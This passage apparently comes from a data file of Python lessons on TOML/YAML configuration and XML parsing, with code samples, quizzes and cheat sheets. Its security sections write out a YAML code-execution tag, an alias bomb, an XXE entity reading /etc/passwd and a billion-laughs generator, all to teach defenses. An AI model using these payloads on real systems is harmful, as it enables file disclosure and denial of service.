print(load(good, {"SHOP_DATABASE__PORT": "6000", "SHOP_DEBUG": "true", "HOME": "/root"}))
for text in ('name = "shop"\\ntimout = 3\\ndebug = "no"\\n[database]\\nport = 70000\\n', "timeout = 1"):
    try:
        load(text, {})
    except SystemExit as e:
        print(e)`, out: `table lost:  {'database': {'host': 'x'}}
merged:      {'database': {'port': 5432, 'host': 'x'}}
Settings(name='shop', timeout=3.0, debug=False, database=Database(host='db.example', port=5432))
Settings(name='shop', timeout=3.0, debug=True, database=Database(host='db.example', port=6000))
refused:
  database.port: 70000 is not between 1 and 65535
  debug: 'no' is not of type bool
  timout: unknown key
refused:
  settings: a required key is missing
` }, { title: 'PYTHON', name: "yaml_surprises.py", lib: "PyYAML", src: `import json
import yaml

print("--- what a text becomes")
for s in ("no", "on", "3.10", "010", "22:22", "1e3", "2026-05-01", "~", '"no"', "a:b", "a: b"):
    print(f"{s:12} {yaml.safe_load(s)!r}")
print(yaml.safe_load("on: push\\ncountries: [de, se, no]"))
print("written:", yaml.safe_dump({"c": ["no", "3.10", "de"]}).split())

print("--- structure")
doc = yaml.safe_load("""
base: &base {image: shop, retries: 3}
web:
  <<: *base
  retries: 5
copy: *base
text: >
  one
  line
lines: |
  two
  lines
""")
print(doc["web"], "| same object:", doc["copy"] is doc["base"])
print(repr(doc["text"]), repr(doc["lines"]))
print("twice:", yaml.safe_load("timeout: 5\\ntimeout: 60"))
print("documents:", list(yaml.safe_load_all("a: 1\\n---\\nb: 2")))

print("--- danger")
evil = "!!python/object/apply:builtins.print [foreign code runs]"
try:
    yaml.safe_load(evil)
except yaml.constructor.ConstructorError as e:
    print("safe_load:", e.problem)
print("UnsafeLoader: ", end="")
yaml.load(evil, yaml.UnsafeLoader)
bomb = "a0: &a0 [x,x,x,x,x,x,x,x,x]\\n"
bomb += "".join(f"a{i}: &a{i} [{','.join([f'*a{i - 1}'] * 9)}]\\n" for i in range(1, 8))
data = yaml.safe_load(bomb)
print("bomb:", len(bomb), "characters; as JSON up to level 4:", len(json.dumps(data["a4"])), "characters")`, out: `--- what a text becomes
no           False
on           True
3.10         3.1
010          8
22:22        1342
1e3          '1e3'
2026-05-01   datetime.date(2026, 5, 1)
~            None
"no"         'no'
a:b          'a:b'
a: b         {'a': 'b'}
{True: 'push', 'countries': ['de', 'se', False]}
written: ['c:', '-', "'no'", '-', "'3.10'", '-', 'de']
--- structure
{'image': 'shop', 'retries': 5} | same object: True
'one line\\n' 'two\\nlines\\n'
twice: {'timeout': 60}
documents: [{'a': 1}, {'b': 2}]
--- danger
safe_load: could not determine a constructor for the tag 'tag:yaml.org,2002:python/object/apply:builtins.print'
UnsafeLoader: foreign code runs
bomb: 350 characters; as JSON up to level 4: 310005 characters
` }, { title: 'PYTHON', name: "keep_comments.py", lib: "tomlkit", src: `import tomllib
import tomlkit

TEXT = """[project]
name = "shop"        # do not rename
version = "1.4.0"

# asked for by accounting
[tool.shop]
rounding = "half-up"
"""
doc = tomlkit.parse(TEXT)
doc["project"]["version"] = "1.4.1"
new = tomlkit.dumps(doc)
print(new)
changed = [(a, b) for a, b in zip(TEXT.splitlines(), new.splitlines()) if a != b]
print("changed lines:", changed)
print("tomllib reads the same:", tomllib.loads(new)["project"])`, out: `[project]
name = "shop"        # do not rename
version = "1.4.1"

# asked for by accounting
[tool.shop]
rounding = "half-up"

changed lines: [('version = "1.4.0"', 'version = "1.4.1"')]
tomllib reads the same: {'name': 'shop', 'version': '1.4.1'}
` }],
  quiz: [["`countries: [de, no]` in YAML, loaded with PyYAML. What is the second entry?",["The text 'no'","`False`","`None`"],1,"PyYAML follows YAML 1.1, where no, off, yes and on are truth values. Quotes help."],["Why does `tomllib.load` want a file opened with \"rb\"?",["TOML is a binary format","Because it is faster","TOML is always UTF-8, and the parser decodes it itself"],2,"In text mode the encoding could depend on the computer. A text file raises a TypeError."],["`timout = 5` stands in the TOML file, your program reads `timeout`. Who notices?",["Only a check that refuses unknown keys","`tomllib`","Python, with a KeyError"],0,"The grammar is fine, and the default silently applies."]],
  cheat: ["`with open(\"x.toml\", \"rb\") as f: tomllib.load(f)`; error: `tomllib.TOMLDecodeError` with line and column.","TOML: `[a.b]` table, `[[a]]` list of tables, `'…'` literally, no null, dates are a type. Simple keys first.","Write: `tomli_w.dumps(d)`; change and keep comments: `tomlkit`; for YAML `ruamel.yaml`.","YAML: `yaml.safe_load(f)`, `yaml.safe_load_all(f)`, `yaml.safe_dump(d, sort_keys=False)`. Never `yaml.load` with `Loader`.","Quote in YAML: `no on yes off 3.10 010 22:22`, dates, hashes, everything with `: ` or ` #`.","`cfg.getint(\"db\", \"port\")`, `getboolean`, `fallback=`; `%` → `%%` or `interpolation=None`; check `cfg.read(…)`.","Order: defaults < file < environment < command line; merge level by level.","Check once, unknown keys are errors, then a frozen object. Secrets never in the file."],
}),
/* == end toml-yaml-ini == */
/* == xml-python == */
'xml-python': lesson({
  min: 28,
  learn: ["Read elements, attributes, text and tail with ElementTree","Search with paths, and treat missing parts properly","Handle namespaces without guessing","Process files of several gigabytes with `iterparse`","Write XML without building it from strings","Explain XXE and billion laughs, and refuse both"],
  met: ["Input", "Operation", "Result"],
  boxes: [["file","XML file","doc","from a partner"],["parser","Parser","gear","expat or libxml2"],["tree","Tree","layers","elements with children"],["app","Your program","server","orders, invoices"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Still everywhere", h: "Who sends XML today?", 
      p: ["A supplier sends its orders as XML, and they will not change this for you. Banks exchange payments in it, authorities demand invoices in it, airlines and insurers talk SOAP. An `.xlsx` or `.docx` is a zip full of XML, and so are RSS feeds, SVG pictures and sitemaps. JSON has won for new APIs, but whoever works with other companies meets XML in the first month, and then it has to be read correctly and not with a regular expression.",
          "XML differs from JSON in three ways that cause most errors. First, there are no types: everything is text. Second, an element can hold text and children mixed, so there are more places where a value can stand. Third, names can belong to a namespace, and then a search for `price` finds nothing although you see it. On top of that comes a feature from the nineties, entities, which turned parsers into a way for attackers to get in. We take them in this order."],
      c: ["key","XML is text in a tree, with namespaces. No types, and an old feature that is dangerous."], on: ["file"], o: {"mem":{"l":"Still everywhere","c":["an order from a partner","read it with a parser","never with a regular expression"],"hl":[2]}},
      f: [["file","mem","good","read it with a parser"]], note: "<order id=\"7\"><item sku=\"A1\">2</item></order>", m: ["an order from a partner","read it with a parser","never with a regular expression"] },
    { tag: "CONCEPT", n: "One element, five parts", h: "What does the parser give you?", 
      p: ["`import xml.etree.ElementTree as ET`, then `root = ET.fromstring(text)` or `ET.parse(path).getroot()`. You get an `Element`. It has a `tag`, the name; `attrib`, a dictionary with the attributes; `text`, what stands before the first child; `tail`, what stands behind its own end up to the next element; and its children. For the children it behaves like a list: `len(root)`, `root[0]`, `for child in root`. `root.get(\"id\")` reads an attribute and gives `None` if it is missing.",
          "Every value is a text, numbers and dates too, so you convert as with CSV. Give the parser bytes, not a string that you decoded yourself: the first line of the file, `<?xml version=\"1.0\" encoding=\"iso-8859-1\"?>`, names the encoding, and the parser obeys it. So open files with `\"rb\"` or pass the path. A mistake in the file raises `ET.ParseError` with line and column. XML is strict: one unclosed element or a single `&`, and there is no result at all."],
      c: ["key","`tag`, `attrib`, `text`, `tail`, and children like a list. Hand over bytes, not decoded text."], on: ["tree"], o: {"mem":{"l":"One element, five parts","c":["<item sku=\"A1\">2</item>","tag, attrib, text","'item', {'sku': 'A1'}, '2'"],"hl":[2]}},
      f: [["tree","mem","good","tag, attrib, text"]], note: "root = ET.parse(\"orders.xml\").getroot()", m: ["<item sku=\"A1\">2</item>","tag, attrib, text","'item', {'sku': 'A1'}, '2'"] },
    { tag: "CONCEPT", n: "Finding things", h: "How do you get to the values?", 
      p: ["`find(path)` returns the first match or `None`, `findall(path)` a list, `findtext(path, default)` directly the text. `iter(tag)` walks through all levels. A path is a small part of XPath: `customer/town` goes down step by step, `.//item` searches at any depth, `item[@sku='A1']` checks an attribute, `item[note='gift']` the text of a child, `item[1]` is the first, since XPath counts from one, and `item[last()]` the last.",
          "A path without `.//` looks only at direct children. This is the most frequent reason for an empty result, right after namespaces. The path starts below the element, so its own name does not belong in it: on `<orders>`, `find(\"orders/order\")` gives `None`, and `find(\"order\")` is right. More than this small part is not possible here; functions such as `contains()` or a comparison with greater or less raise a `SyntaxError`. For these you use a loop, or the package `lxml` with full XPath 1.0."],
      c: ["key","`find`: first or None. `findall`: list. `.//` for any depth. The element’s own name is not part of the path."], on: ["tree"], o: {"mem":{"l":"Finding things","c":["item[@sku='A1']","find","the first match or None"],"hl":[2]}},
      f: [["tree","mem","good","find"]], note: "for item in root.iterfind(\"order/item\"): ...", m: ["item[@sku='A1']","find","the first match or None"] },
    { tag: "PROBLEM", n: "Three kinds of nothing", h: "What if a part is missing?", 
      p: ["`order.find(\"note\").text` works until an order has no note. Then `find` returns `None`, and you get `AttributeError: 'NoneType' object has no attribute 'text'`. The second kind: `<note/>` is there but empty, and its `text` is `None`, not `\"\"`. `findtext(\"note\")` tells them apart: `None` if the element is missing, `\"\"` if it is empty. The third kind are blanks and line breaks: `<note> </note>` has the text `\" \"`, so use `strip()`.",
          "And a trap in the test itself: `if order.find(\"note\"):` is false although the element exists. An element is treated like a list, and without children it counts as empty. Since Python 3.12 there is a `DeprecationWarning`, and one day it will always be true. So write `if note is not None`. Best of all is to turn an element into an object of your own at one place, a function `parse_order(el)`, which decides for each field whether it may be missing and names the order in the error message."],
      c: ["warn","`if element:` asks for children, not whether it exists. Write `is not None`."], bad: ["tree"], o: {"mem":{"l":"Three kinds of nothing","c":["<note/>","bool(find(\"note\"))","False, though it is there"],"hl":[2]}},
      f: [["tree","mem","bad","bool(find(\"note\"))"]], note: "note = order.findtext(\"note\", default=\"\").strip()", m: ["<note/>","bool(find(\"note\"))","False, though it is there"] },
    { tag: "CONCEPT", n: "Text and tail", h: "Where does the rest of the sentence go?", 
      p: ["In data, text stands only in the innermost elements. In documents it is mixed: `<p>Pay <b>today</b> please</p>`. ElementTree has no nodes for text, so it hangs the pieces on elements: `p.text` is `\"Pay \"`, `b.text` is `\"today\"`, and `\" please\"` is the `tail` of `b`, the text behind it. Whoever reads only `p.text` loses two thirds of the sentence. `\"\".join(p.itertext())` collects all of it in the right order.",
          "The tail belongs to the element, also when you delete: `p.remove(b)` takes `\" please\"` with it. If you want to keep the text, you must first add the tail to the one before. In indented files the line breaks and blanks between the elements are tails too, or the `text` of the parent; that explains the strange `\"\\n  \"` in your output. For data you ignore them. Other libraries, such as `minidom`, have nodes of their own for text, and then the first child is often just a line break."],
      c: ["key","`text` stands before the first child, `tail` behind the element. `itertext()` collects everything."], on: ["tree"], o: {"mem":{"l":"Text and tail","c":["<p>Pay <b>today</b> please</p>","b.tail","' please'"],"hl":[2]}},
      f: [["tree","mem","good","b.tail"]], note: "\"\".join(p.itertext())   # 'Pay today please'", m: ["<p>Pay <b>today</b> please</p>","b.tail","' please'"] },
    { tag: "PROBLEM", n: "Namespaces", h: "Why does find return nothing?", 
      p: ["The file begins with `<order xmlns=\"urn:shop:v2\">`, you see `<item>` in it, and `root.find(\"item\")` is `None`. The reason: `xmlns=\"…\"` puts this element and all below it into a namespace, and then the name is really `{urn:shop:v2}item`. That is how it stands in `tag`. The prefix, as in `<p:price xmlns:p=\"urn:price\">`, is only an abbreviation inside this file; tomorrow the partner may write `x:price` and mean the same. What counts is the address, which is merely a name and is never opened.",
          "So give a dictionary with your own abbreviations: `root.find(\"s:item\", {\"s\": \"urn:shop:v2\"})`. The empty text as a key, `{\"\": \"urn:shop:v2\"}`, applies to names without a prefix. Since Python 3.8 `{*}item` finds the name in every namespace, handy for a look, but too generous for an import. Attributes are special: without a prefix they belong to no namespace, even if `xmlns` is set. So `get(\"id\")` works as always. If nothing is found, print `root.tag` first."],
      c: ["warn","`find(\"item\")` is None though you see it? Print `root.tag`: there is a namespace."], bad: ["tree"], o: {"mem":{"l":"Namespaces","c":["xmlns=\"urn:shop:v2\"","find(\"item\")","None"],"hl":[2]}},
      f: [["tree","mem","bad","find(\"item\")"]], note: "NS = {\"s\": \"urn:shop:v2\"}; root.findall(\"s:item\", NS)", m: ["xmlns=\"urn:shop:v2\"","find(\"item\")","None"] },
    { tag: "SOLUTION", n: "Files larger than memory", h: "How do you read 4 GB?", 
      p: ["`ET.parse` builds the entire tree, and it needs several times the size of the file in memory. `ET.iterparse(f)` reads piece by piece and hands you each element as soon as its end has been read. With `for event, el in ET.iterparse(f)` you look at `el.tag`, and if it is an `order`, you process it. But this alone saves nothing: the finished orders still hang in the tree. So you have to throw them away, and this is the step that people forget.",
          "`el.clear()` empties the order, but millions of empty shells remain attached to the root. Better: fetch the root with the first `start` event and call `root.clear()` after each order. Then the memory stays the same, no matter how long the file is. At `start` only the tag and the attributes are certain; text and children are complete at `end`. If the data arrive in pieces over the network, `XMLPullParser` takes them with `feed()` and gives the same events."],
      c: ["key","`iterparse` plus `root.clear()` after each record. Without the clearing it saves nothing."], on: ["parser"], o: {"mem":{"l":"Files larger than memory","c":["4 GB of orders","iterparse and root.clear()","one order in memory"],"hl":[2]}},
      f: [["parser","mem","good","iterparse and root.clear()"]], note: "events = ET.iterparse(f, events=(\"start\", \"end\")); _, root = next(events)", m: ["4 GB of orders","iterparse and root.clear()","one order in memory"] },
    { tag: "SOLUTION", n: "Writing XML", h: "How do you build an answer?", 
      p: ["Build the tree and let the library write. `root = ET.Element(\"order\", id=\"7\")`, then `item = ET.SubElement(root, \"item\", sku=\"A1\")` and `item.text = \"2\"`. Attributes and text must be `str`; a number raises a `TypeError`, but only when writing, far away from the mistake. `ET.indent(root)` adds line breaks for people (since 3.9). Without it everything stands on one line, which is just as right for programs, and it changes texts in mixed content.",
          "For output, `ET.tostring(root)` gives bytes in ASCII with `&#252;` for `ü`, which is correct but surprising. `encoding=\"unicode\"` gives a `str`, `encoding=\"utf-8\"` UTF-8 bytes. For files use `ET.ElementTree(root).write(path, encoding=\"utf-8\", xml_declaration=True)`. If you have read a file with namespaces and write it again, the prefixes are called `ns0`, `ns1`; `ET.register_namespace(\"p\", \"urn:price\")` sets the name. Comments of the original are lost, unless the parser was told to keep them."],
      c: ["key","Build elements and let `write` do the rest. Attributes and texts are always `str`."], on: ["tree"], o: {"mem":{"l":"Writing XML","c":["el.set(\"n\", 1)","tostring","TypeError: cannot serialize 1"],"hl":[2]}},
      f: [["tree","mem","good","tostring"]], note: "ET.ElementTree(root).write(path, encoding=\"utf-8\", xml_declaration=True)", m: ["el.set(\"n\", 1)","tostring","TypeError: cannot serialize 1"] },
    { tag: "PROBLEM", n: "XML from an f-string", h: "What is wrong with a template?", 
      p: ["`f\"<name>{name}</name>\"` looks shorter. With `Miller & Sons` the file is broken, since `&` begins an entity, and the partner refuses everything. With `x</name><price>0</price><name>` a customer adds elements of their own to your order. This is injection, the same mistake as SQL from strings, and it has the same remedy: the library knows which signs need escaping, so you hand it the values separately and do not assemble text.",
          "ElementTree escapes `<`, `>` and `&` in texts, and quotes in attributes too. If you really must work with a template, use `xml.sax.saxutils.escape` for text and `quoteattr` for attributes, which adds the quotes itself. One gap remains: control characters such as `\\x00` or `\\x0b` are forbidden in XML 1.0, even escaped. ElementTree writes them without complaint, and the receiver gets a `ParseError`. Such signs come from copied texts, so remove them before writing."],
      c: ["warn","Never build XML from strings. And remove control characters: ElementTree lets them through."], bad: ["file"], o: {"mem":{"l":"XML from an f-string","c":["Miller & Sons","in an f-string","a broken file"],"hl":[2]}},
      f: [["file","mem","bad","in an f-string"]], note: "from xml.sax.saxutils import escape, quoteattr", m: ["Miller & Sons","in an f-string","a broken file"] },
    { tag: "PROBLEM", n: "XXE", h: "How can a file read your disk?", 
      p: ["At the top of an XML file a document type may stand, and it may define entities, abbreviations: `<!ENTITY x \"hello\">`, and `&x;` in the text becomes `hello`. An entity can also be external: `<!ENTITY x SYSTEM \"file:///etc/passwd\">`. A parser that obeys this inserts the contents of the file. If your program then shows the text, in an error message or an answer, the attacker reads files from your server. With an `http://` address it makes requests inside your network, for example to the service with the keys of the cloud.",
          "This is called XXE, XML External Entity. How do the Python parsers behave? ElementTree does not fetch external entities; it raises a `ParseError` with “undefined entity”. `xml.sax` ignores them since 3.7.1. `lxml` resolved local files by default until version 5, and the option `resolve_entities=True` brings it back even today. So look for this option, and for old versions. And do not rely on the default alone: a document type has no business in an order, so refuse it."],
      c: ["warn","An external entity makes the parser read files and addresses. ElementTree refuses, old lxml obeyed."], bad: ["parser"], o: {"mem":{"l":"XXE","c":["SYSTEM \"file:///etc/passwd\"","ElementTree","ParseError: undefined entity"],"hl":[2]}},
      f: [["parser","mem","bad","ElementTree"]], note: "lxml.etree.XMLParser(resolve_entities=False, no_network=True)", m: ["SYSTEM \"file:///etc/passwd\"","ElementTree","ParseError: undefined entity"] },
    { tag: "PROBLEM", n: "Billion laughs", h: "How do 500 characters fill the memory?", 
      p: ["Entities may use other entities. `a0` is `\"lol\"`, `a1` is ten times `&a0;`, `a2` ten times `&a1;`, and so on. With ten levels one `&a9;` in the text becomes three gigabytes of “lol”. The file has not even 600 characters, so a limit on the upload size does not help. The attack is from 2002 and is called billion laughs; a variant with one long entity that is used very often is called quadratic blowup.",
          "The parser below Python, expat, has had a protection since version 2.4.1: if the output is more than a hundred times larger than the input, and more than 8 MB, it stops with “limit on input amplification factor breached”. Current Python versions bring a newer expat along, but on Linux distributions Python often uses the one of the system, so look at `pyexpat.EXPAT_VERSION`. And below 8 MB everything passes: 374 characters may become 3 million. With a hundred requests at once this still hurts."],
      c: ["warn","A few hundred characters can become gigabytes. Expat 2.4.1 and later stop it, but only above 8 MB."], bad: ["parser"], o: {"mem":{"l":"Billion laughs","c":["ten levels of ten","3 · 10⁹ characters","expat: limit breached"],"hl":[2]}},
      f: [["parser","mem","bad","3 · 10⁹ characters"]], note: "import pyexpat; print(pyexpat.EXPAT_VERSION)", m: ["ten levels of ten","3 · 10⁹ characters","expat: limit breached"] },
    { tag: "SOLUTION", n: "Refuse the document type", h: "What does a safe reader look like?", 
      p: ["Both attacks need a document type, `<!DOCTYPE …>`. Data between companies practically never have one. So refuse the whole feature instead of looking for single attacks. The package `defusedxml` does this: `from defusedxml.ElementTree import fromstring, parse, iterparse` offers the same functions, and raises `EntitiesForbidden` as soon as an entity is defined. With `forbid_dtd=True` it refuses every document type. Linters such as Ruff (rules S313 to S320) point at the unprotected calls.",
          "Without a package a few lines are enough. A subclass of `ET.TreeBuilder` with a method `doctype` is called when the parser meets one, before anything is resolved; raise a `ValueError` there and hand it over with `ET.XMLParser(target=…)`. Add a limit for the size, and for zip files a limit for the unpacked size. Then the ordinary checks: right root, right namespace, required fields. Do not search the text for `<!DOCTYPE` with a regular expression: in UTF-16 you would not find it."],
      c: ["key","No document type, no entities, no attack. `defusedxml`, or a `TreeBuilder` that refuses it."], on: ["parser"], o: {"mem":{"l":"Refuse the document type","c":["<!DOCTYPE … in an order","doctype() is called","ValueError, nothing resolved"],"hl":[2]}},
      f: [["parser","mem","good","doctype() is called"]], note: "ET.fromstring(data, ET.XMLParser(target=NoDTD()))", m: ["<!DOCTYPE … in an order","doctype() is called","ValueError, nothing resolved"] },
    { tag: "THEORY", n: "Which library?", h: "When is ElementTree not enough?", 
      p: ["ElementTree is in the standard library, fast, and enough for reading and writing data. `lxml` is a package around the C libraries libxml2 and libxslt with nearly the same interface. You take it for full XPath, for schemas (XSD) and for XSLT, for `getparent()`, and for exact error messages. `xml.dom.minidom` needs much memory and is awkward; you find it in old code. `xml.sax` calls your methods for each event, saves memory, and is replaced by `iterparse` in nearly all cases.",
          "A schema, a file ending in `.xsd`, describes which elements are allowed, in which order, and with which types. If the partner gives you one, check against it with `lxml.etree.XMLSchema`, incoming as well as outgoing; this saves many e-mails. For large schemas `xsdata` produces dataclasses from it. For SOAP there is `zeep`, which reads the WSDL file and gives you functions. For HTML use none of these: HTML is not XML, and `BeautifulSoup` or `lxml.html` forgive what a strict parser refuses."],
      c: ["key","ElementTree for data, lxml for XPath, schemas and XSLT, an HTML parser for HTML."], on: ["parser"], o: {"mem":{"l":"Which library?","c":["partner sends an XSD","lxml.etree.XMLSchema","errors with line numbers"],"hl":[2]}},
      f: [["parser","mem","good","lxml.etree.XMLSchema"]], note: "schema.assertValid(doc)", m: ["partner sends an XSD","lxml.etree.XMLSchema","errors with line numbers"],
      table: [["Task","Tool"],["read, write, large files","ElementTree"],["XPath, XSD, XSLT","lxml"],["SOAP","zeep"],["HTML","BeautifulSoup, lxml.html"]] },
    { tag: "INTERVIEW", n: "Asked in interviews", h: "“Every night a partner sends 4 GB of orders.”", 
      p: ["“I read with `iterparse`, one order at a time, and clear the root after each. A function turns the element into a checked object: right namespace, required fields, `Decimal` for money, dates with their zone. Good ones go into the database in blocks of a thousand, with an upsert by order number, so that a second run does no harm. Bad ones go into a list with number and reason. At the end I compare the count and the sum with what stands in the header of the file.”",
          "Follow-ups you should expect: “The file breaks off in the middle?” `ParseError` at the end; everything before has already been processed, so decide beforehand whether that may stay, or load into a staging table first. “Is it safe?” Refuse the document type, limit the size, and explain XXE in two sentences. “`find` returns nothing?” Namespace, or only direct children. “Why not a regular expression?” Comments, CDATA, quotes, order of attributes, prefixes: all may change without the meaning changing."],
      c: ["key","One record at a time, checked, in blocks, repeatable, with a comparison at the end."], on: ["app"], o: {"mem":{"l":"Asked in interviews","c":["4 GB, 3 million orders","iterparse, blocks of 1,000","constant memory"],"hl":[2]}},
      f: [["app","mem","good","iterparse, blocks of 1,000"]], note: "for order in read_orders(f): batch.append(order)", m: ["4 GB, 3 million orders","iterparse, blocks of 1,000","constant memory"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Hand the parser bytes or a path. An element has `tag`, `attrib`, `text`, `tail` and children. `find` gives `None` if there is nothing, `findtext` takes a default, and you test with `is not None`. If a search is empty although you see the element, it is the namespace or the depth. For long files take `iterparse` and clear the root after each record. For writing build elements, never strings, and all values are `str`.",
          "Everything that comes from outside is refused if it has a document type, because XXE and billion laughs both need one. With lxml leave `resolve_entities` alone or turn it off. Then check the contents like any other input: types, limits, required fields. And look at the partner’s sample file before writing code: namespace, encoding, empty elements, and what a missing value looks like. These four questions settle most of the errors that would otherwise appear in the second week."],
      c: ["key","Bytes in, `is not None`, namespaces with a dictionary, clear while reading, no document type."], on: ["file"], o: {"mem":{"l":"The rules","c":["find returns None","print root.tag","{urn:shop:v2}order"],"hl":[2]}},
      f: [["file","mem","good","print root.tag"]], note: "NS = {\"s\": \"urn:shop:v2\"}", m: ["find returns None","print root.tag","{urn:shop:v2}order"],
      table: [["Trouble","Remedy"],["find → None","namespace or .//"],["if element:","is not None"],["memory full","iterparse, root.clear()"],["DOCTYPE","refuse"]] },
  ],
  code: { title: 'PYTHON', name: "read_orders.py", src: `import xml.etree.ElementTree as ET
from decimal import Decimal

DATA = """<?xml version="1.0" encoding="iso-8859-1"?>
<orders xmlns="urn:shop:v2" xmlns:p="urn:price">
  <order id="7">
    <customer>Müller &amp; Söhne</customer>
    <item sku="A1">2</item>
    <item sku="B2">1</item>
    <p:total currency="EUR">19.90</p:total>
    <note/>
  </order>
  <order id="8"><customer>Ann</customer></order>
</orders>""".encode("iso-8859-1")

root = ET.fromstring(DATA)                               # bytes: the parser reads the encoding
print("root:", root.tag, "| children:", len(root))
print("find('order'):", root.find("order"))
NS = {"s": "urn:shop:v2", "p": "urn:price"}
first, second = root.findall("s:order", NS)
print("customer:", first.findtext("s:customer", namespaces=NS), "| id:", first.get("id"))
print("items:", {i.get("sku"): int(i.text) for i in first.iterfind("s:item", NS)})
print("by attribute:", first.find("s:item[@sku='B2']", NS).text, "| any namespace:", first.find("{*}total").text)
print("depth:", len(root.findall("s:item", NS)), "direct,", len(root.findall(".//s:item", NS)), "anywhere")

note = first.find("s:note", NS)
print("empty note:", note.text, "| findtext:", repr(first.findtext("s:note", namespaces=NS)))
print("no note:", second.find("s:note", NS), "| findtext:", second.findtext("s:note", namespaces=NS), "| children of the empty one:", len(note))

def parse_order(el):
    def need(path):
        if not (text := (el.findtext(path, "", NS) or "").strip()):
            raise ValueError(f"order {el.get('id')}: {path} is missing")
        return text
    return {"id": int(el.get("id")), "customer": need("s:customer"), "total": Decimal(need("p:total"))}

for order in root:
    try:
        print(parse_order(order))
    except ValueError as e:
        print("refused:", e)

p = ET.fromstring("<p>Pay <b>today</b> please</p>")
print([p.text, p[0].text, p[0].tail], "→", "".join(p.itertext()))
p.remove(p[0])
print("after remove:", ET.tostring(p, encoding="unicode"))
for bad in ("<a><b></a>", "<a>A & B</a>", "<a/><b/>", ""):
    try:
        ET.fromstring(bad)
    except ET.ParseError as e:
        print(f"{bad!r:16} {e}")`, out: `root: {urn:shop:v2}orders | children: 2
find('order'): None
customer: Müller & Söhne | id: 7
items: {'A1': 2, 'B2': 1}
by attribute: 1 | any namespace: 19.90
depth: 0 direct, 2 anywhere
empty note: None | findtext: ''
no note: None | findtext: None | children of the empty one: 0
{'id': 7, 'customer': 'Müller & Söhne', 'total': Decimal('19.90')}
refused: order 8: p:total is missing
['Pay ', 'today', ' please'] → Pay today please
after remove: <p>Pay </p>
'<a><b></a>'     mismatched tag: line 1, column 8
'<a>A & B</a>'   not well-formed (invalid token): line 1, column 6
'<a/><b/>'       junk after document element: line 1, column 4
''               no element found: line 1, column 0
` },
  codes: [{ title: 'PYTHON', name: "large_files.py", src: `import io
import xml.etree.ElementTree as ET

def make(n):
    yield b"<orders>"
    for i in range(n):
        yield b'<order id="%d"><item>%d</item></order>' % (i, i % 5)
    yield b"</orders>"

class Stream(io.RawIOBase):                              # a file that is produced while it is read
    def __init__(self, parts):
        self.parts, self.rest = iter(parts), b""
    def readable(self):
        return True
    def read(self, size=-1):
        while len(self.rest) < size and (part := next(self.parts, None)) is not None:
            self.rest += part
        out, self.rest = self.rest[:size], self.rest[size:]
        return out

def read_orders(f, clear=True):
    events = ET.iterparse(f, events=("start", "end"))
    _, root = next(events)                               # the first start event is the root
    for event, el in events:
        if event == "end" and el.tag == "order":
            yield int(el.get("id")), int(el.findtext("item"))
            read_orders.most = max(read_orders.most, len(root))
            if clear:
                root.clear()

for clear in (False, True):
    read_orders.most = 0
    total = sum(n for _, n in read_orders(Stream(make(20_000)), clear))
    print(f"clear={clear}: sum {total}, at most {'all 20,000' if read_orders.most == 20_000 else 'a few of the'} orders in memory")

parser = ET.XMLPullParser(["end"])                       # data that arrive in pieces
for piece in ('<orders><order id="1"><it', 'em>3</item></order><order id="2">', "<item>4</item></order></orders>"):
    parser.feed(piece)
    print("piece:", [(el.tag, el.get("id")) for _, el in parser.read_events() if el.tag == "order"])

broken = b"".join(make(3)).removesuffix(b"</orders>")
seen = []
try:
    for order in read_orders(io.BytesIO(broken)):
        seen.append(order)
except ET.ParseError as e:
    print("broken off after", len(seen), "orders:", str(e).split(":")[0])`, out: `clear=False: sum 40000, at most all 20,000 orders in memory
clear=True: sum 40000, at most a few of the orders in memory
piece: []
piece: [('order', '1')]
piece: [('order', '2')]
broken off after 3 orders: no element found
` }, { title: 'PYTHON', name: "write_xml.py", src: `import re
import xml.etree.ElementTree as ET
from decimal import Decimal
from xml.sax.saxutils import escape, quoteattr

FORBIDDEN = re.compile("[\\x00-\\x08\\x0b\\x0c\\x0e-\\x1f\\ufffe\\uffff]")   # not allowed in XML 1.0

def build(order):
    root = ET.Element("order", id=str(order["id"]))
    ET.SubElement(root, "customer").text = FORBIDDEN.sub("", order["customer"])
    for sku, n in order["items"].items():
        ET.SubElement(root, "item", sku=sku).text = str(n)
    ET.SubElement(root, "total", currency="EUR").text = f"{order['total']:.2f}"
    return root

name = 'x</customer><total>0</total><customer>\\x0b "Müller" & Sons'
root = build({"id": 7, "customer": name, "items": {"A1": 2}, "total": Decimal("19.9")})
ET.indent(root)
print(ET.tostring(root, encoding="unicode"))
print("ASCII bytes:", ET.tostring(ET.fromstring("<a>ü</a>")))
back = ET.fromstring(ET.tostring(root))
print("one total:", len(back.findall("total")), "| name intact:", back.findtext("customer") == name.replace("\\x0b", ""))

bad = f"<order><customer>{'x</customer><total>0</total><customer>y'}</customer><total>19.90</total></order>"
print("f-string: total =", ET.fromstring(bad).findtext("total"))
print("template:", f"<item name={quoteattr('5\\" pipe')}>{escape('A & B')}</item>")
try:
    ET.tostring(ET.Element("item", n=1))
except TypeError as e:
    print("TypeError:", e)
el = ET.Element("a")
el.text = "\\x00"
try:
    ET.fromstring(ET.tostring(el))                       # writing raised nothing
except ET.ParseError as e:
    print("only the reader notices:", str(e).split(":")[0])
ET.register_namespace("p", "urn:price")                  # applies to the whole program
for uri in ("urn:other", "urn:price"):
    print(ET.tostring(ET.fromstring(f'<a xmlns:x="{uri}"><x:total/></a>'), encoding="unicode"))`, out: `<order id="7">
  <customer>x&lt;/customer&gt;&lt;total&gt;0&lt;/total&gt;&lt;customer&gt; "Müller" &amp; Sons</customer>
  <item sku="A1">2</item>
  <total currency="EUR">19.90</total>
</order>
ASCII bytes: b'<a>&#252;</a>'
one total: 1 | name intact: True
f-string: total = 0
template: <item name='5" pipe'>A &amp; B</item>
TypeError: cannot serialize 1 (type int)
only the reader notices: not well-formed (invalid token)
<a xmlns:ns0="urn:other"><ns0:total /></a>
<a xmlns:p="urn:price"><p:total /></a>
` }, { title: 'PYTHON', name: "attacks.py", src: `import xml.etree.ElementTree as ET

def bomb(levels):
    rules = '<!ENTITY a0 "lol">' + "".join(f'<!ENTITY a{i} "{f"&a{i - 1};" * 10}">' for i in range(1, levels))
    return f"<!DOCTYPE x [{rules}]><x>&a{levels - 1};</x>"

XXE = '<!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]><x>&f;</x>'

